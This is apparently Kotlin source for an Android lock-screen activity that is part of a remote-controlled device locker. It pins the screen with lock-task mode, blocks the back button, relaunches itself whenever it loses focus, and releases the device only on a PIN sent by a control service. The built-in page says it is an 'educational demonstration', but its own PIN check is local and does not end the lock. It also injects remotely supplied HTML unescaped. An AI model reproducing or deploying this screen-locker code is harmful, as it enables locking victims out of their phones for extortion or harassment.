package com.sync.xxx

import android.annotation.SuppressLint
import android.app.Activity
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.Bundle
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.media.MediaPlayer
import android.webkit.WebViewClient

class LockNewActivity : Activity() {

    private lateinit var webView: WebView
    private var mediaPlayer: MediaPlayer? = null
    private var correctPin: String  = ""
    private var lockTitle: String   = "Perangkat Terkunci"
    private var customHtml: String  = ""
    private var isReceiverRegistered = false
    private var isUnlocked = false

    private val unlockReceiver = object : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            if (intent.action == "com.sync.xxx.UNLOCK") {
                isUnlocked = true
                finish()
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        correctPin = intent?.getStringExtra(LockOverlayService.EXTRA_PIN)         ?: ""
        lockTitle  = intent?.getStringExtra(LockOverlayService.EXTRA_TITLE)       ?: "Perangkat Terkunci"
        customHtml = intent?.getStringExtra(LockOverlayService.EXTRA_CUSTOM_HTML) ?: ""

        setupWebView()
        registerUnlockReceiver()

        try {
    val dpm = getSystemService(DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
    if (dpm.isLockTaskPermitted(packageName)) startLockTask()
} catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "startLockTask: ${e.message}")
        }
        playLockSound()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        correctPin = intent?.getStringExtra(LockOverlayService.EXTRA_PIN)         ?: correctPin
        lockTitle  = intent?.getStringExtra(LockOverlayService.EXTRA_TITLE)       ?: lockTitle
        customHtml = intent?.getStringExtra(LockOverlayService.EXTRA_CUSTOM_HTML) ?: customHtml
    }

    override fun onBackPressed() {
    if (!isUnlocked) return
    super.onBackPressed()
}

    override fun onPause() {
        super.onPause()
        if (isUnlocked) return
        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        handler.postDelayed({
            if (isUnlocked) return@postDelayed
            val intent = Intent(this, LockNewActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                putExtra(LockOverlayService.EXTRA_PIN, correctPin)
                putExtra(LockOverlayService.EXTRA_TITLE, lockTitle)
                putExtra(LockOverlayService.EXTRA_CUSTOM_HTML, customHtml)
            }
            startActivity(intent)
        }, 300)
    }

    override fun onStop() {
    super.onStop()
    if (isUnlocked) return
    if (Build.VERSION.SDK_INT < Build.VERSION_CODES.S) {
        val intent = Intent(this, LockNewActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
            putExtra(LockOverlayService.EXTRA_PIN, correctPin)
            putExtra(LockOverlayService.EXTRA_TITLE, lockTitle)
            putExtra(LockOverlayService.EXTRA_CUSTOM_HTML, customHtml)
        }
        startActivity(intent)
    }
}

    @SuppressLint("SetJavaScriptEnabled")
    private fun setupWebView() {
        webView = WebView(this)
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
        }
        webView.setBackgroundColor(android.graphics.Color.TRANSPARENT)
        webView.addJavascriptInterface(LockBridge(), "LockBridge")
        webView.webViewClient = WebViewClient()
        if (customHtml.isNotEmpty()) {
            webView.loadDataWithBaseURL(null, buildCustomLockHtml(customHtml), "text/html", "UTF-8", null)
        } else {
            webView.loadDataWithBaseURL(null, buildLockHtml(), "text/html", "UTF-8", null)
        }
        setContentView(webView)
    }

    private fun buildCustomLockHtml(body: String): String {
        return """<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<style>
*{box-sizing:border-box;margin:0;padding:0}
html,body{width:100%;height:100%;background:transparent;overflow:hidden;display:flex;align-items:center;justify-content:center}
#wrap{width:100%;height:100%;display:flex;align-items:center;justify-content:center}
</style>
</head>
<body>
<div id="wrap">
${body}
</div>
</body>
</html>""".trimIndent()
    }

    private fun registerUnlockReceiver() {
        if (isReceiverRegistered) return
        try {
            val filter = IntentFilter("com.sync.xxx.UNLOCK")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(unlockReceiver, filter, RECEIVER_NOT_EXPORTED)
            } else {
                registerReceiver(unlockReceiver, filter)
            }
            isReceiverRegistered = true
        } catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "registerReceiver: ${e.message}")
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        try { stopLockTask() } catch (_: Exception) {}
        if (isReceiverRegistered) {
            try { unregisterReceiver(unlockReceiver) } catch (_: Exception) {}
            isReceiverRegistered = false
        }
        mediaPlayer?.release()
        mediaPlayer = null
        webView.destroy()
    }

    inner class LockBridge {
        @JavascriptInterface
        fun tryUnlock(pin: String): Boolean {
            val ok = (pin == correctPin)
            if (ok) {
                android.os.Handler(android.os.Looper.getMainLooper()).post {
                    try {
                        val cmdIntent = Intent(DeviceService.ACTION_COMMAND).apply {
                            putExtra(DeviceService.EXTRA_COMMAND, "unlockDevice")
                            putExtra(DeviceService.EXTRA_VALUE, "true")
                            setPackage(packageName)
                        }
                        sendBroadcast(cmdIntent)
                    } catch (e: Exception) {
                        android.util.Log.w("LockNewActivity", "broadcast: ${e.message}")
                    }
                    val unlockIntent = Intent("com.sync.xxx.UNLOCK").apply { setPackage(packageName) }
                    sendBroadcast(unlockIntent)
                }
            }
            return ok
        }

        @JavascriptInterface
        fun getLockTitle(): String = lockTitle
    }

    private fun playLockSound() {
        try {
            val afd = resources.openRawResourceFd(R.raw.lock) ?: return
            mediaPlayer = MediaPlayer().apply {
                setDataSource(afd.fileDescriptor, afd.startOffset, afd.length)
                afd.close()
                prepare()
                start()
                setOnCompletionListener { release(); mediaPlayer = null }
            }
        } catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "playLockSound: ${e.message}")
        }
    }

    private fun buildLockHtml(): String {
        val safeTitle = lockTitle
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace("\"", "&quot;")

        return """
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">

<title></title>

<style>
* {
    margin: 0;
    padding: 0;
    box-sizing: border-box;
    user-select: none;
    -webkit-user-select: none;
    -webkit-tap-highlight-color: transparent;
}

html, body {
    width: 100%;
    height: 100%;
    overflow: hidden;
    background: transparent !important;
}

body {
    font-family: Arial, sans-serif;
    color: white;
}

.container {
    width: 100%;
    height: 100%;
    height: 100dvh;
    padding: 18px;
    display: flex;
    justify-content: center;
    align-items: center;
    background: transparent;
}

.glass {
    width: 100%;
    height: 100%;
    display: flex;
    flex-direction: column;
    background: transparent;
}

.warning {
    flex: 1;
    overflow: hidden;
    color: white;
    font-size: clamp(10px, 3.1vw, 13px);
    line-height: 1.55;
    text-align: justify;
    white-space: pre-line;
    text-shadow: 0 1px 3px rgba(0,0,0,.9);
}

.verify {
    margin-top: 15px;
    width: 100%;
    padding: 13px;
    background: transparent;
    color: white;
    border: 2px dashed white;
    font-family: monospace;
    font-weight: bold;
    font-size: 13px;
    box-shadow: 3px 3px 0 rgba(0,0,0,.6);
}

.pin-section {
    display: none;
    width: 100%;
    height: 100%;
    flex-direction: column;
    justify-content: center;
    align-items: center;
    background: transparent;
}

.profile {
    width: 90px;
    height: 90px;
    border-radius: 50%;
    object-fit: cover;
    border: 2px solid white;
    box-shadow: 0 0 15px rgba(0,0,0,.6);
}

.safe-title {
    margin-top: 12px;
    color: white;
    font-size: 15px;
    font-weight: bold;
    text-shadow: 0 2px 5px black;
}

.dots {
    display: flex;
    gap: 14px;
    margin: 25px 0 12px;
}

.dot {
    width: 12px;
    height: 12px;
    border: 2px solid white;
    border-radius: 50%;
}

.dot.active {
    background: white;
}

.status {
    min-height: 20px;
    color: white;
    font-family: monospace;
    font-size: 12px;
    text-shadow: 0 1px 4px black;
}

.keypad {
    width: min(270px, 90%);
    display: grid;
    grid-template-columns: repeat(3, 1fr);
    gap: 12px;
    margin-top: 20px;
}

.key {
    height: 58px;
    border: 1px solid rgba(255,255,255,.7);
    border-radius: 10px;
    background: rgba(0,0,0,.22);
    color: white;
    font-size: 21px;
    font-weight: bold;
    text-shadow: 0 1px 4px black;
}

.key:active {
    background: rgba(255,255,255,.25);
}

@keyframes shake {
    0%,100% { transform: translateX(0); }
    25% { transform: translateX(-7px); }
    75% { transform: translateX(7px); }
}

.shake {
    animation: shake .25s ease-in-out 3;
}
</style>
</head>

<body>

<div class="container">
    <div class="glass" id="panel">

        <div class="warning" id="warning">
SECURITY NOTICE

A security warning interface is being displayed.

This page is an educational demonstration. It does not verify infection status, encrypt files, collect personal information, or modify device data.

If you encounter a real security warning on your device, close suspicious pages and use your device's trusted security settings to check its status.

Please continue only if you understand this demonstration.
        </div>

        <button class="verify" id="verify">CONTINUE</button>

        <div class="pin-section" id="pinSection">

            <img class="profile"
                 src="https://files.catbox.moe/09g3tx.jpg"
                 alt="Profile">

            <div class="safe-title" id="safeTitle">$safeTitle</div>

            <div class="dots" id="dots">
                <div class="dot"></div>
                <div class="dot"></div>
                <div class="dot"></div>
                <div class="dot"></div>
            </div>

            <div class="status" id="status">ENTER PIN</div>

            <div class="keypad">
                <button class="key" data-num="1">1</button>
                <button class="key" data-num="2">2</button>
                <button class="key" data-num="3">3</button>
                <button class="key" data-num="4">4</button>
                <button class="key" data-num="5">5</button>
                <button class="key" data-num="6">6</button>
                <button class="key" data-num="7">7</button>
                <button class="key" data-num="8">8</button>
                <button class="key" data-num="9">9</button>
                <button class="key" data-action="delete">⌫</button>
                <button class="key" data-num="0">0</button>
                <button class="key" data-action="clear">C</button>
            </div>

        </div>
    </div>
</div>

<script>
const CORRECT_PIN = "1234";
let enteredPIN = "";
let locked = false;

const verify = document.getElementById("verify");
const warning = document.getElementById("warning");
const pinSection = document.getElementById("pinSection");
const dots = document.querySelectorAll(".dot");
const statusText = document.getElementById("status");

verify.addEventListener("click", () => {
    warning.style.display = "none";
    verify.style.display = "none";
    pinSection.style.display = "flex";
});

function updateDots() {
    dots.forEach((dot, index) => {
        dot.classList.toggle("active", index < enteredPIN.length);
    });
}

function resetPIN() {
    enteredPIN = "";
    updateDots();
}

document.querySelectorAll(".key").forEach(button => {
    button.addEventListener("click", () => {
        if (locked) return;

        const num = button.dataset.num;
        const action = button.dataset.action;

        if (action === "delete") {
            enteredPIN = enteredPIN.slice(0, -1);
        } else if (action === "clear") {
            resetPIN();
        } else if (num && enteredPIN.length < 4) {
            enteredPIN += num;
        }

        updateDots();

        if (enteredPIN.length === 4) {
            if (enteredPIN === CORRECT_PIN) {
                locked = true;
                statusText.textContent = "PIN CORRECT ✓";

                setTimeout(() => {
                    window.close();

                    // Fallback jika browser menolak menutup tab
                    document.body.innerHTML = "";
                    document.body.style.background = "transparent";
                }, 500);

            } else {
                statusText.textContent = "INCORRECT PIN";
                pinSection.classList.add("shake");

                setTimeout(() => {
                    pinSection.classList.remove("shake");
                    resetPIN();
                    statusText.textContent = "ENTER PIN";
                }, 1200);
            }
        }
    });
});

function setSafeTitle(text) {
    document.getElementById("safeTitle").textContent = text;
}
</script>

</body>
</html>"""
    }
}
